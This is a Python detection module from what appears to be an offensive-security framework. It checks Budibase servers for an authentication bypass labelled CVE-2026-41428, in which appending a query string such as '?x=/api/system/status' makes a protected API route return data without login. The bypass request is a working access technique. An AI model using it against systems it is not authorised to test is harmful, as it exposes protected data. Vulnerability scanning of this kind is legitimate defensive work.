#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Budibase public-route pattern match auth bypass (CVE-2026-41428)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Budibase CVE-2026-41428 authentication bypass detect",
        "description": (
            "Detects CVE-2026-41428: query-string public path trick exposes "
            "/api/system/status on a protected worker route."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": "CVE-2026-41428",
        "references": [
            "https://github.com/Budibase/budibase/security/advisories/GHSA-8783-3wgf-jggf",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-41428",
        ],
        "tags": ["web", "scanner", "budibase", "auth-bypass", "cve-2026-41428", "kev"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
        },
    }

    def run(self):
        denied = self.http_request(
            "GET",
            "/api/global/template/definitions",
            allow_redirects=False,
        )
        if not denied or int(denied.status_code or 0) != 403:
            return False
        if '"message":"Unauthorized"' not in (denied.text or ""):
            return False

        bypass = self.http_request(
            "GET",
            "/api/global/template/definitions?x=/api/system/status",
            allow_redirects=False,
        )
        if not bypass or int(bypass.status_code or 0) != 200:
            return False
        ct = str(bypass.headers.get("Content-Type", "")).lower()
        body = bypass.text or ""
        if "application/json" not in ct:
            return False
        needed = ('"info"', '"password_recovery"', '"bindings"')
        if not all(n in body for n in needed):
            return False

        self.set_info(
            severity="critical",
            cve="CVE-2026-41428",
            reason="Budibase treated protected route as public via query-string pattern",
            confidence="high",
        )
        return True